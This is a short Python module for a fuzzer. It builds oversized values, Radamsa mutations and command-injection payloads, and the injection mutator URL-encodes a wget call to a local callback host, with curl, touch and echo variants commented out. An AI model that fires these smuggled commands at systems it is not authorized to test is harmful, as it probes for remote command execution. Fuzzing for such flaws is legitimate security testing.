from pyradamsa import Radamsa

class MutationStrategy:
    def __init__(self) -> None:
        self.rad = Radamsa()

    def str_mutator(self, data):
        res = []
        res.append(data)
        res.append(data * 100)
        res.append(data * 200)
        return res

    def num_mutator(self, data):
        res = []
        res.append(b"1")
        res.append(b"65535")
        res.append(b"1"*2000)
        return res
    
    def radamsa_mutator(self, data, times):
        mutated_variants = [self.rad.fuzz(data) for _ in range(times)]
        return mutated_variants

    def inject_mutator(self, map_id):
        res = []
        # res.append(f"`touch /tmp/{map_id}`".encode())
        # res.append(f"`echo {map_id} > /tmp/{map_id}`".encode())
        res.append(f"%0awget%09http://192.168.0.226:8081/?id={map_id}%0a".encode())
        # res.append(f"%0acurl%09http://192.168.0.226:8081/?id={map_id}%0a".encode())


        return res

    def mutator(self, data, dtype):
        res = None
        if dtype == "num":
            res = self.num_mutator(data)
        elif dtype == "str":
            res = self.str_mutator(data)
        else:
            pass

        return res